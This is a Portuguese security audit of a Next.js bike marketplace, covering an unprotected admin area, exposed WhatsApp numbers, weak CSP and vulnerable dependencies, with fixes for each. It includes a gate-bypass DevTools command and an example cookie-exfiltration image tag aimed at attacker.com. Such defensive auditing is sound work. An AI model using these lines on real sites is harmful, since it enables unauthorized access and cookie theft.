# Security Report — PedalMarket

- **Data:** 2026-12-07
- **Versão auditada:** 0.1.0 (branch `master`, HEAD atual)
- **Stack:** Next.js 16.2.9 (App Router) + React 19.2.4 + TypeScript 5 + Tailwind 4 + Zod 4.4.3
- **Fase do projeto:** validação local, sem banco real, sem autenticação real
- **Escopo:** código-fonte em `/Users/guilhermealbertini/pedalmarket` (app, components, lib, types, next.config.ts, package.json)

---

## Sumário executivo

- **Score geral de segurança:** **3.5 / 10** (reprovado para produção).
- Em fase de validação local o projeto é aceitável, porém **NÃO pode ser publicado em produção sem retrabalho estrutural**.
- Riscos mais graves:
  1. **Admin totalmente desprotegido no servidor.** O PIN gate é client-side (`sessionStorage`) com PIN `"1234"` hardcoded, e a server action `setListingStatus` aceita qualquer `id`/`status` sem autenticação, sem CSRF token adicional e sem rate limit. Qualquer usuário pode moderar anúncios.
  2. **Vazamento massivo de dados pessoais (LGPD).** Números de WhatsApp (dado pessoal) são renderizados em HTML público, em `generateStaticParams`, no sitemap e no RSC payload — passíveis de scraping em massa. Não há consentimento LGPD explícito nem meio de exclusão.
  3. **Persistência insegura em arquivo JSON.** `lib/store.ts` usa `fs.writeFileSync` sem lock → race conditions com corrupção/perda de dados em concorrência. Em serverless (Vercel) o filesystem é efêmero / read-only, logo o fluxo quebra em produção.
  4. **CSP permissivo demais.** `script-src 'unsafe-inline'`, `img-src https:` (qualquer host HTTPS), ausência de `frame-ancestors`, `require-trusted-types-for`, e falta COOP/COEP/CORP.
  5. **19 vulnerabilidades em dependências** (2 críticas / 8 high / 9 moderate) — inclui Next.js com RCE não autenticado em várias rotas do pipeline de imagem.
  6. **URLs de foto não validadas contra `javascript:` / `data:`** no server action (apenas `new URL(val)` aceita qualquer protocolo), permitindo XSS via imagem em telas que renderizam o link cru (e Open Redirect em contextos indiretos).

**Bloqueia lançamento em produção:** **SIM.** Corrigir todos os itens CRÍTICO e ALTO antes do go-live.

---

## Vulnerabilidades encontradas

### [CRÍTICO] Admin sem autenticação real — PIN gate puramente client-side
- **Localização:** `app/admin/PinGate.tsx:5`, `app/admin/PinGate.tsx:14-20`, `app/admin/page.tsx:224-230`
- **Descrição:** O gate do `/admin` é um componente `"use client"` com PIN `"1234"` hardcoded e persistência em `sessionStorage`. O servidor renderiza e envia o payload do admin (incluindo toda a lista de anúncios com WhatsApp) **antes** de qualquer verificação. O gate apenas esconde o DOM. Com `view-source:` ou interceptando o RSC payload, qualquer visitante vê todos os anúncios pendentes e WhatsApp dos vendedores. Além disso, basta executar `sessionStorage.setItem("pm_admin_unlocked", "true")` no DevTools e recarregar para passar pelo gate.
- **Impacto:** acesso total à moderação (aprovar/rejeitar anúncios de terceiros), vazamento de WhatsApp em texto claro, repudiação de ações administrativas (sem log), facilitação de fraude no marketplace.
- **Recomendação:**
  - Em produção, trocar por autenticação server-side real (e.g. NextAuth, Auth.js, Supabase Auth) com cookie `HttpOnly; Secure; SameSite=Strict`.
  - Adicionar **middleware** (`middleware.ts`) que bloqueie qualquer requisição a `/admin*` sem sessão válida, retornando 404 para não revelar a existência da rota.
  - Até a implementação final, mover o gate para um Route Handler/Middleware server-side validando um PIN em env var (não no bundle do client), com rate limit em memória.
  - Nunca enviar RSC payload de `/admin` para usuários não autorizados.
- **Bloqueia lançamento:** **SIM**

---

### [CRÍTICO] Server Action `setListingStatus` sem autenticação, autorização ou validação
- **Localização:** `app/admin/actions.ts:7-13`
- **Descrição:** A Server Action é marcada `"use server"` e exportada, logo é **invocável por qualquer cliente HTTP** conhecendo o endpoint de Server Actions do Next. Não há:
  - checagem de sessão/autorização,
  - validação de `id` (aceita qualquer string → poderia ser usada para enumerar IDs ou injetar NUL bytes futuramente se store virar banco),
  - validação do `status` (o tipo TS não existe em runtime; qualquer valor é gravado em `all[idx].status`),
  - CSRF token ou verificação de origem,
  - rate limit, nem logging.
- **Impacto:** vandalismo em massa (atacante aprova/rejeita qualquer anúncio alheio), corrupção da persistência (`"status": "<xss>"`), facilitação de fraude no marketplace.
- **Recomendação:**
  ```ts
  import { z } from "zod";
  import { requireAdmin } from "@/lib/auth"; // implementar
  const schema = z.object({
    id: z.string().regex(/^(?:[0-9]+|s-\d+-[a-z0-9]{5})$/),
    status: z.enum(["pending", "published", "rejected"]),
  });
  export async function setListingStatus(id: string, status: string) {
    await requireAdmin();                // 401 se não autenticado
    const parsed = schema.safeParse({ id, status });
    if (!parsed.success) throw new Error("bad input");
    updateStatus(parsed.data.id, parsed.data.status);
    revalidatePath("/admin");
  }
  ```
- **Bloqueia lançamento:** **SIM**

---

### [CRÍTICO] WhatsApp exposto publicamente em HTML/RSC — raspagem trivial
- **Localização:** `app/anuncios/[id]/page.tsx:67-170` (passado como prop para `ContactButton`), `components/ContactButton.tsx:10-16`, `app/anuncios/[id]/page.tsx:32-34` (`generateStaticParams` gera página estática para **todos** os listings), `lib/data/listings.ts` (22 WhatsApp hardcoded)
- **Descrição:** O número de WhatsApp é dado pessoal (LGPD art. 5º I). O componente `ContactButton` recebe `whatsapp` como prop → o número aparece no **HTML renderizado** (SSG), no **RSC payload** e no **JS bundle serializado** da página. Um scraper que faça `GET /sitemap.xml` + `GET /anuncios/<id>` em sequência coleta **todos** os WhatsApp em questão de segundos. Sem rate limit, sem CAPTCHA, sem revelação sob clique.
- **Impacto:** LGPD — tratamento sem base legal clara (não há consentimento específico do vendedor para publicação); compliance (coleta sem finalidade legítima explicitada; sem direito ao esquecimento implementado); exposição a spam/phishing em massa dos vendedores; dano reputacional e multas (ANPD até 2% do faturamento, limitado a R$ 50M por infração).
- **Recomendação:**
  - Revelar o WhatsApp **somente após clique** via Route Handler autenticado por rate limit (`POST /api/listings/[id]/contact`) que retorna o número → o número **nunca** vai no HTML.
  - Alternativa: gerar um **deeplink wa.me curto/tokenizado** (proxy) sem expor o número bruto.
  - Mascarar sempre no HTML (`+55 (11) 9****-***01`).
  - Adicionar checkbox LGPD explícito no formulário `/anunciar` ("Autorizo a publicação do meu WhatsApp...") com data e versão do termo gravadas.
  - Implementar endpoint "excluir meus dados".
- **Bloqueia lançamento:** **SIM**

---

### [ALTO] Falta validação de protocolo nas URLs de foto — XSS/SSRF/javascript: payload
- **Localização:** `app/anunciar/actions.ts:9-20`, `app/anunciar/actions.ts:40-42`
- **Descrição:** `optionalUrl` e `foto1` usam `z.string().url()` / `new URL(val)`. O construtor `URL` aceita qualquer esquema válido — `javascript:`, `data:`, `vbscript:`, `file:`, `ftp:`, `blob:`. O campo é persistido como `photos[]`. Hoje a renderização é via `next/image` (que em princípio só carrega remotePatterns), mas o mesmo valor é usado em `openGraph.images[].url` (`app/anuncios/[id]/page.tsx:56`) e em `twitter.images` sem filtragem, podendo gerar meta tags maliciosas. Se futuramente algum componente renderizar `<a href={photo}>` ou `<img src={photo}>` cru (fora do `next/image`), vira XSS imediato.
- **Impacto:** XSS reflected/stored (via meta tags), injeção de conteúdo em preview de redes sociais, SSRF do image optimizer (combinado com CVE do Next — veja abaixo), phishing com preview manipulado.
- **Recomendação:**
  ```ts
  const safeUrl = z.string().refine((val) => {
    try { const u = new URL(val); return u.protocol === "https:"; } catch { return false; }
  }, "Somente URLs https://");
  // E whitelist de hosts (os mesmos do next.config.ts remotePatterns):
  const ALLOWED_HOSTS = /\.(imgur\.com|googleusercontent\.com)$|^placehold\.co$/;
  ```
  Aplicar a `foto1/2/3`. Mesmo tratamento ao construir OG tags.
- **Bloqueia lançamento:** **SIM** (ou até lançamento, basta restringir protocolo e host)

---

### [ALTO] Zod no server action pode exaurir memória (CVE-2026-xxxx, GHSA-mrhx-c7xc-m3w5)
- **Localização:** `package.json:15` (zod `^4.4.3`), `app/anunciar/actions.ts:77`
- **Descrição:** `npm audit` reporta HIGH em Zod `<4.6.6`: "Zod can exhaust memory while validating oversized constrained collections". A server action aceita `unknown` do cliente e passa direto para `submitSchema.safeParse(data)`. Como não há limite de payload antes do parse, um atacante pode postar JSON gigante.
- **Impacto:** DoS por exaustão de memória do server Node.
- **Recomendação:** `npm i zod@^4.6.6`. Além disso, limitar explicitamente o tamanho do corpo da Server Action (Next 16 permite config `serverActions: { bodySizeLimit: '1mb' }` em `next.config.ts`).
- **Bloqueia lançamento:** **SIM**

---

### [ALTO] Next.js 16.2.9 — 12+ CVEs incluindo RCE não autenticado em image optimization
- **Localização:** `package.json:12` (`next: 16.2.9`)
- **Descrição:** `npm audit` lista vulnerabilidades críticas:
  - **GHSA-2464-fhr4-w9xw** — Unauthenticated RCE no Image Optimization API com SVG.
  - **GHSA-2xp9-vwfh-vxw4** — Unauthenticated RCE no Image Optimization com AVIF.
  - **GHSA-p293-qw3h-jr36** — Unauthenticated RCE em servidores Windows.
  - **GHSA-cjq9-62q9-8jv4** — SSRF no Image Optimization.
  - **GHSA-vcvr-r3jv-pc5j** — RCE em `next/og ImageResponse`.
  - **GHSA-6gpp-xcg3-4w24** — Middleware bypass (App Router + Turbopack + locale).
  - **GHSA-p9j2-gv94-2wf4** — SSRF em rewrites.
  - **GHSA-955p-x3mx-jcvp** — Disclosure de Server Function endpoints.
  - Vários DoS e cache poisoning.
  Atualmente o projeto usa `unoptimized` em `next/image` (reduz exposição a parte do image optimizer), mas o resto do payload de ataque continua acessível.
- **Impacto:** RCE, SSRF, cache poisoning, disclosure. Comprometimento total do server se publicado em produção com essa versão.
- **Recomendação:** `npm i next@^16.5.1` (fix disponível via `npm audit fix --force`), rodar testes de regressão. Programar rotina de `npm audit` semanal e Dependabot/Renovate.
- **Bloqueia lançamento:** **SIM**

---

### [ALTO] JSON store com race condition + filesystem efêmero em serverless
- **Localização:** `lib/store.ts:17-48`
- **Descrição:**
  1. `readSubmitted()` + `writeSubmitted()` são read-modify-write **não atômicos**. Duas submissões simultâneas via `appendListing` sobrescrevem uma à outra (perda silenciosa de dados).
  2. `fs.writeFileSync` não é atômico no POSIX (não escreve em tmpfile + rename) — crash durante escrita pode deixar `submitted.json` corrompido; o `try/catch` em `readSubmitted` silencia o erro e **retorna `[]`** (perda total de dados).
  3. Em Vercel/Serverless, `process.cwd()` aponta para `/var/task`, que é **read-only**. `appendListing` lançará `EROFS`, e a server action retornará 500 — formulário quebrado em produção.
  4. Em self-host com vários workers Node, cada processo lê a cópia em cache do `require` dos mock listings, mas o arquivo é compartilhado → inconsistências.
- **Impacto:** perda de dados, corrupção, bug funcional em produção.
- **Recomendação:** substituir por banco real antes do go-live (Supabase/Postgres/SQLite via Turso). Para extensão local, usar `proper-lockfile` + `fs.promises.rename` (escrita atômica em tmp + rename) e `AsyncMutex`.
- **Bloqueia lançamento:** **SIM**

---

### [ALTO] CSP com `script-src 'unsafe-inline'` e `img-src https:` muito permissivo
- **Localização:** `next.config.ts:5-16`
- **Descrição:**
  - `script-src 'self' 'unsafe-inline'` anula a proteção XSS da CSP — qualquer `<script>` inline injetado executa.
  - `img-src 'self' data: blob: https:` permite **qualquer** host HTTPS como imagem — útil para exfiltração via `<img src="https://attacker.com/log?cookie=...">` em cenários de HTML injection.
  - Faltam: `frame-ancestors 'none'` (já coberto por `X-Frame-Options: DENY`, mas CSP é o padrão moderno), `upgrade-insecure-requests`, `block-all-mixed-content`.
  - Falta `Cross-Origin-Opener-Policy`, `Cross-Origin-Embedder-Policy`, `Cross-Origin-Resource-Policy`.
  - CSP é aplicado via `headers()` para `/(.*)`, porém Next 16 serve algumas rotas estáticas sem passar nas headers (OK por defeito, mas confirmar).
- **Impacto:** facilita XSS, exfiltração, clickjacking em contextos específicos.
- **Recomendação:**
  - Em produção, migrar para CSP com `nonce` por request (Next 16 suporta via middleware) e remover `unsafe-inline` do `script-src`.
  - Restringir `img-src` à mesma lista de `remotePatterns`.
  - Adicionar:
    ```
    "frame-ancestors 'none'",
    "upgrade-insecure-requests",
    ```
  - Headers extra:
    ```ts
    { key: "Cross-Origin-Opener-Policy", value: "same-origin" },
    { key: "Cross-Origin-Resource-Policy", value: "same-site" },
    ```
- **Bloqueia lançamento:** **SIM** (parcial — remover `unsafe-inline` e endurecer `img-src`)

---

### [ALTO] `getListingById` e `generateStaticParams` expõem anúncios `pending` como públicos
- **Localização:** `lib/store.ts:57-67`, `app/anuncios/[id]/page.tsx:32-34`
- **Descrição:** `getListingById` filtra **apenas** `status !== "rejected"` → anúncios `pending` (não moderados) ficam acessíveis publicamente por URL direta (`/anuncios/s-<ts>-<rand>`). Com `dynamicParams = true`, qualquer anúncio enviado via `/anunciar` se torna acessível antes da moderação. Isto quebra a premissa do fluxo de moderação do `/admin`.
- **Impacto:** publicação sem revisão → conteúdo abusivo, spam, dados ilegais (pornografia, armas, dados de terceiros) visíveis até que o admin modere.
- **Recomendação:** trocar o filtro para `l.status === "published"`. Mesma mudança no sitemap. Submissões novas devem retornar uma página "em análise" e não um link público.
- **Bloqueia lançamento:** **SIM**

---

### [ALTO] Sitemap vaza todos os anúncios pendentes com WhatsApp e permite enumeração/scraping
- **Localização:** `app/sitemap.ts:48-53`
- **Descrição:** `getAllListings()` retorna somente `published`, mas junto com os `mockListings` (que são fixture pública) — OK. O problema é duplo:
  1. Em produção, se a correção do item acima for feita e o sitemap só contemplar `published`, ainda assim a página de detalhe entrega WhatsApp no HTML (vide CRÍTICO acima).
  2. `sitemap.ts` chama `getAllListings()` → `readSubmitted()` → leitura síncrona do disco a cada hit em `/sitemap.xml`. Sem cache → DoS trivial.
- **Impacto:** harvesting completo dos contatos; DoS.
- **Recomendação:** cachear `/sitemap.xml` (`revalidate = 3600`), excluir WhatsApp do payload da página, mascarar.
- **Bloqueia lançamento:** **SIM** (depende das correções CRÍTICO 1 e 3)

---

### [MÉDIO] Discrepância cliente/servidor na validação de WhatsApp — bypass trivial
- **Localização:** `app/anunciar/page.tsx:53-55` vs `app/anunciar/actions.ts:48-52`
- **Descrição:** No cliente, o DDD só precisa ser `>= 11`. No servidor, exige `11 <= DDD <= 99`. Baixo impacto, mas o inverso também ocorre: no servidor não há validação de que o estado está em `BR_STATES` (aceita qualquer string de 2 caracteres, mesmo `XX`, `  `, ou com caractere de controle).
- **Impacto:** dados inconsistentes no store (estado inválido quebra filtros e sitemap), ausência de "defense in depth".
- **Recomendação:** no server, importar `BR_STATES` do cliente (ou de módulo comum) e usar `z.enum([...BR_STATES])`.
- **Bloqueia lançamento:** NÃO (correção fácil)

---

### [MÉDIO] Campos de texto sem sanitização HTML — XSS stored em futuros contextos
- **Localização:** `app/anunciar/actions.ts:26-29` (`titulo`, `descricao`, `marca`, `modelo`), `app/anuncios/[id]/page.tsx:153-162` (render direto via JSX)
- **Descrição:** Hoje o JSX escapa texto, logo não há XSS imediato. **Mas**:
  - `generateMetadata` retorna `description.slice(0, 155)` que é usado em `<meta>` tags — se o Next não escapar (verificar comportamento), caracteres como `"` escapam da tag.
  - `openGraph.title`, `twitter.title` recebem `listing.title` cru.
  - O `title` também vai para `reportSubject = encodeURIComponent(...)` → OK, mas `mailto:` com título manipulado pode vazar tokens via CRLF (CVE classe mailto header injection) se a URL for aberta em certos clientes legados.
  - Quando migrar para notificações por e-mail/SMS do vendedor com o `title` injetado, qualquer HTML passa.
- **Impacto:** XSS futuro iminente assim que qualquer canal renderizar HTML; e-mail header injection se o texto cair em `Subject:` do SMTP sem sanitização.
- **Recomendação:**
  - Strip explícito de caracteres de controle e `<`, `>`, `\r`, `\n` nos campos textuais do server action.
  - Centralizar sanitização (e.g. `DOMPurify` server-side) antes de persistir.
  - Validar `title` contra regex `/^[^\r\n<>]{5,120}$/`.
- **Bloqueia lançamento:** NÃO

---

### [MÉDIO] ID de anúncio usando `Math.random()` — colisão/predição
- **Localização:** `app/anunciar/actions.ts:89`
- **Descrição:** `id = "s-" + Date.now() + "-" + Math.random().toString(36).slice(2, 7)` tem só ~24 bits de entropia e `Math.random()` **não é cryptographically secure**. Dois submits no mesmo milissegundo têm chance não desprezível (1/60M) de colidir, e `Math.random` é previsível (atacante que observa alguns IDs pode prever o próximo) — permite enumeração proativa de anúncios recém-criados antes da moderação.
- **Impacto:** colisão de ID sobrescreve dados; enumeração dirigida.
- **Recomendação:** `crypto.randomUUID()` ou `crypto.randomBytes(8).toString("hex")`.
- **Bloqueia lançamento:** NÃO

---

### [MÉDIO] `remotePatterns` com wildcard amplo — SSRF via image optimizer
- **Localização:** `next.config.ts:29-34`
- **Descrição:** `{ protocol: "https", hostname: "**.imgur.com" }` e `"**.googleusercontent.com"` permitem subdomínios arbitrários controlados por atacante (ex.: `attacker-controlled.imgur.com` se o atacante registrar um subdomínio usando serviço de hospedagem Imgur). Combinado com CVEs do Next Image Optimizer, aumenta a superfície. **Nota**: hoje o projeto usa `unoptimized`, mitigando; mas se isso mudar, o risco volta.
- **Impacto:** SSRF, carregamento de conteúdo de terceiros em preview social.
- **Recomendação:** restringir a hosts específicos (`i.imgur.com`, `lh3.googleusercontent.com`) sem wildcard, e remover domínios não usados. Idealmente usar bucket próprio (Supabase Storage) em produção.
- **Bloqueia lançamento:** NÃO (hoje; SIM se habilitar optimizer)

---

### [MÉDIO] Falta `Permissions-Policy` endurecida e headers de proteção adicionais
- **Localização:** `next.config.ts:18-25`
- **Descrição:** `Permissions-Policy` só restringe `camera/microphone/geolocation`. Faltam `payment=()`, `usb=()`, `interest-cohort=()`, `fullscreen=()`, `clipboard-read=()`, `clipboard-write=()`. Faltam `Cross-Origin-Opener-Policy`, `Cross-Origin-Resource-Policy`, `X-Permitted-Cross-Domain-Policies: none`, `Clear-Site-Data` no logout (quando houver).
- **Impacto:** superfície marginalmente maior para ataques de side-channel/COOP.
- **Recomendação:** ampliar `Permissions-Policy` e adicionar COOP/CORP conforme item CSP.
- **Bloqueia lançamento:** NÃO

---

### [MÉDIO] CookieConsent é "aceite/rejeite" puramente visual — não bloqueia cookies
- **Localização:** `components/CookieConsent.tsx:6-43`
- **Descrição:** Clicar "Rejeitar" apenas fecha o banner (`setVisible(false)`), sem persistir a escolha e sem bloquear cookies de fato (não há analytics ainda, mas quando houver, esse botão não cumprirá o que diz).
- **Impacto:** LGPD — "dark pattern"/consentimento inválido; multa potencial.
- **Recomendação:** armazenar consentimento em cookie próprio (`cookie_consent=essential|all`), checar antes de inicializar analytics, exibir banner enquanto não houver escolha.
- **Bloqueia lançamento:** NÃO (hoje não há analytics, mas corrigir antes de plugar)

---

### [BAIXO] Formulário enviado em `GET` por erro de UX não aplica — OK, mas `noValidate` + `type="url"` inconsistentes
- **Localização:** `app/anunciar/page.tsx:266, 532-562`
- **Descrição:** `noValidate` no form desliga a validação HTML nativa; inputs `type="url"` ainda ajudam só em sugestão. O erro aqui é mínimo (UX), não segurança.
- **Impacto:** nenhum.
- **Recomendação:** nenhuma.
- **Bloqueia lançamento:** NÃO

---

### [BAIXO] `openWhatsApp` não valida `whatsapp` no cliente antes de abrir — Open Redirect de baixo risco
- **Localização:** `components/ContactButton.tsx:11-16`
- **Descrição:** `window.open(\`https://wa.me/55${whatsapp}?text=${msg}\`, "_blank", "noopener,noreferrer")` — o valor de `whatsapp` vem props do server. Se o pipeline permitir `whatsapp` contendo `?x=&evil=<url>` (hoje não permite por conta do regex no server, bom), o `?text` seria duplicado — mas o `wa.me` só interpreta o primeiro argumento. **Bom**: usa `noopener,noreferrer`. **Nota**: valor é interpolado em template string sem escaping — se futuramente o server relaxar o regex, um atacante poderia injetar `https://attacker.com/#` (improvável porque `wa.me/55` fica à esquerda, mas um `whatsapp="/@attacker.com/"` quebraria).
- **Impacto:** teórico, baixo.
- **Recomendação:** `encodeURIComponent(whatsapp)` antes de interpolar; adicionar regex de sanidade no client também (defense in depth).
- **Bloqueia lançamento:** NÃO

---

### [BAIXO] `generateStaticParams` + anúncios submetidos → build poluído
- **Localização:** `app/anuncios/[id]/page.tsx:32-34`
- **Descrição:** `generateStaticParams` só lista `listings` (mocks), mas `dynamicParams = true` permite renderizar dinamicamente qualquer outro `id`. Bom. Porém, com `revalidate = 30` e um atacante gerando IDs aleatórios, cada `GET` dispara uma nova página ISR que fica em cache 30s → inflate do cache; combinado com Next CVEs de cache poisoning, risco aumenta.
- **Impacto:** amplificação de DoS/cache fill.
- **Recomendação:** no page component, retornar `notFound()` cedo se o ID não casar com regex, antes de bater no store.
- **Bloqueia lançamento:** NÃO

---

### [BAIXO] `preco` aceita 10.000.000 (R$ 10 mi) — não é problema de segurança, mas de qualidade de dados
- **Localização:** `app/anunciar/actions.ts:37`
- **Descrição:** `z.coerce.number().positive().max(10_000_000)`. Em runtime, após `d.preco * 100` → `priceCents` pode chegar a 1 bilhão de centavos. Não causa problema técnico, só sujeira de dados. Além disso, no cliente (`page.tsx:44`) não há `max` → mismatch cliente/servidor (defense-in-depth OK porque é restrito server-side).
- **Impacto:** anúncios zoeira/spam.
- **Recomendação:** `max(200_000)` (R$ 200k parece suficiente para bikes high-end). Alinhar client/server.
- **Bloqueia lançamento:** NÃO

---

### [BAIXO] Validação de WhatsApp aceita números com padrão "repetição parcial"
- **Localização:** `app/anunciar/actions.ts:52-56`
- **Descrição:** A regra `!val.split("").every(c => c === val[0])` rejeita apenas números com **todos** os dígitos iguais (`11111111111`). Mas `12345678900`, `10101010101`, `99988877766` passam. Para fraude, isto não é crítico.
- **Impacto:** anúncios fake.
- **Recomendação:** considerar integrar um serviço de validação de WhatsApp real (ex.: envio de código no onboarding) — fora do escopo atual, mas registrar para produção.
- **Bloqueia lançamento:** NÃO

---

### [BAIXO] `description.slice(0, 155)` em meta tag pode quebrar UTF-8 e deixar meta mal formada
- **Localização:** `app/anuncios/[id]/page.tsx:42`
- **Descrição:** `String.prototype.slice` opera em unidades UTF-16; cortar no meio de um surrogate pair (emojis) ou grapheme cluster pode gerar caracteres inválidos na meta.
- **Impacto:** nenhum de segurança; só cosmético.
- **Recomendação:** `Array.from(description).slice(0,155).join('')`.
- **Bloqueia lançamento:** NÃO

---

### [INFO] `AGENTS.md` / `CLAUDE.md` versionados — verificar se expõem segredos
- **Localização:** `AGENTS.md`, `CLAUDE.md`
- **Descrição:** Arquivos de contexto do projeto estão no repo. Verificar que não vazam credenciais, URLs de staging ou PINs. (O PIN já está hardcoded no código, então nada pior pode vir daqui.)
- **Recomendação:** antes de tornar o repo público, auditar esses arquivos; incluir em `.gitignore` se tiverem dados internos.
- **Bloqueia lançamento:** NÃO

---

### [INFO] `.gitignore` já exclui `data/submitted.json` — bom
- **Localização:** `.gitignore:44`
- **Descrição:** Boa prática: submissões locais não vão para o git. Nenhum `.env` committed.
- **Recomendação:** adicionar também `.vercel/`, `.turbo/`, `*.local.env`.
- **Bloqueia lançamento:** NÃO

---

### [INFO] `robots.ts` já desallow `/admin`, `/meus-anuncios`, `/api/` — bom, mas não é defesa
- **Localização:** `app/robots.ts:11`
- **Descrição:** Robots.txt é um pedido educado, não uma proteção. Páginas sensíveis **precisam** de auth server-side (ver CRÍTICO). Boa prática como complemento.
- **Bloqueia lançamento:** NÃO

---

### [INFO] Metadata `robots: { index: false, follow: false }` no admin — bom
- **Localização:** `app/admin/page.tsx:11-13`
- **Descrição:** correto para evitar indexação; não substitui auth.

---

### [INFO] `getAllListings()` é chamado em **cada** request de `/sitemap.xml`, `/anuncios`, `/categorias/[slug]` → I/O síncrono em disco por requisição
- **Localização:** `lib/store.ts:17-25`
- **Descrição:** `fs.readFileSync` em hot path é lento e bloqueante para o event loop. Em produção causa latência; combinado com DoS leve, paralisa o server. Não é **segurança** no sentido clássico, mas é vetor de DoS de baixo custo.
- **Recomendação:** cache em memória com TTL, ou substituir por DB.
- **Bloqueia lançamento:** NÃO (hoje; SIM antes de prod)

---

### [INFO] `/meus-anuncios` mostra mock de 5 anúncios reais sem autenticação
- **Localização:** `app/meus-anuncios/page.tsx:9`
- **Descrição:** Em "demo mode" mostra sempre os mesmos 5 anúncios. Não expõe WhatsApp (dado está nos mocks mas só é renderizado em `/anuncios/[id]`). Risco atual zero, mas o padrão é perigoso se alguém esquecer de remover antes do go-live.
- **Recomendação:** adicionar banner claro + flag `NEXT_PUBLIC_DEMO_MODE` para impedir build em prod com a flag.
- **Bloqueia lançamento:** NÃO

---

## Checklist OWASP Top 10 (2021)

| # | Categoria | Status | Observação |
|---|---|---|---|
| A01 | Broken Access Control | **FALHA CRÍTICA** | Admin sem auth server-side; server action sem authorization; `pending` listings acessíveis por URL. |
| A02 | Cryptographic Failures | **FALHA** | PIN em plaintext no bundle; IDs com `Math.random()` (não CSPRNG); WhatsApp em texto claro no HTML. |
| A03 | Injection | **PARCIAL** | Zod cobre tipos, mas falta sanitização HTML/controle; URL permite `javascript:`; sem SQL (ainda), sem shell. |
| A04 | Insecure Design | **FALHA** | JSON store com race; fluxo de moderação sem autenticação; coleta de dados pessoais sem design de retenção/exclusão. |
| A05 | Security Misconfiguration | **FALHA** | CSP com `unsafe-inline`; `img-src https:`; `remotePatterns` muito largos; faltam COOP/CORP. |
| A06 | Vulnerable & Outdated Components | **FALHA CRÍTICA** | 19 vulns (2 críticas, 8 high, 9 moderate); Next com múltiplos RCEs. |
| A07 | Identification & Authentication Failures | **FALHA CRÍTICA** | Não há autenticação real; PIN hardcoded; sem rate limit; sem MFA; sem logout. |
| A08 | Software & Data Integrity Failures | **FALHA** | JSON store sem transação/checksum; sem verificação de integridade das submissões; sem signing de artifacts. |
| A09 | Security Logging & Monitoring | **FALHA** | Zero logging estruturado; sem alerta em mudança de status; sem audit trail do admin. |
| A10 | Server-Side Request Forgery (SSRF) | **PARCIAL** | Image Optimization CVE listada; `remotePatterns` com wildcard aumenta risco; mitigado hoje por `unoptimized`. |

---

## Itens OK (o que já está bem implementado)

- **Server Action com `"use server"` + Zod**: a entrada é validada antes de persistir (bom padrão).
- **`next/image` com `unoptimized`** reduz exposição às CVEs de image optimization do Next.
- **`X-Frame-Options: DENY`** + `base-uri 'self'` + `object-src 'none'` + `frame-src 'none'` em CSP — defesas sólidas contra clickjacking e Flash/plugin legacy.
- **HSTS** com `max-age=31536000; includeSubDomains`.
- **Referrer-Policy** `strict-origin-when-cross-origin` — razoável.
- **`noopener,noreferrer`** em `window.open` do `ContactButton` — previne tabnabbing.
- **`metadata.robots: { index: false, follow: false }`** no `/admin`.
- **`.gitignore`** cobre `.env*` e `/data/submitted.json`.
- **`revalidate = 30`** na página de detalhe limita staleness.
- **Separação client/server**: Server Action isolada em `actions.ts` com `"use server"` no topo.
- **Validação condicional** de campos bike-only via `superRefine` — bom uso do Zod.
- **`encodeURIComponent`** no `openWhatsApp` para o `text`.
- **`rel`-like `noopener,noreferrer`** via 3º argumento do `window.open`.
- **Cookie consent** presente (ainda que cosmético — vide item MÉDIO).

---

## Resumo de ações prioritárias para destravar o lançamento

1. **Autenticação real** no `/admin` + server middleware + authorization na server action (CRÍTICO 1 e 2).
2. **Esconder WhatsApp do HTML público**: revelar só sob clique + rate limit + tokenização (CRÍTICO 3).
3. **Atualizar Next para 16.5.1+** e Zod para 4.6.6+ (ALTO 5 e 6).
4. **Validar protocolo HTTPS + hosts whitelist** nas URLs de foto (ALTO 4).
5. **Mover para banco real** (Supabase) antes de prod — remove ALTO 7 (race + fs efêmero).
6. **Filtrar `getListingById` por `status === "published"`** e adicionar fluxo "aguardando moderação" (ALTO 8).
7. **Endurecer CSP** (remover `unsafe-inline`, restringir `img-src`, adicionar COOP/CORP) (ALTO 9).
8. **Consentimento LGPD** explícito no formulário + endpoint de exclusão.
9. **Logging/audit trail** para ações do admin.
10. **Rate limit** em todas as server actions (Upstash, Vercel KV ou similar).

**Veredito:** projeto não está pronto para produção. Em ambiente local de validação, os riscos são aceitáveis desde que o servidor não seja exposto publicamente.
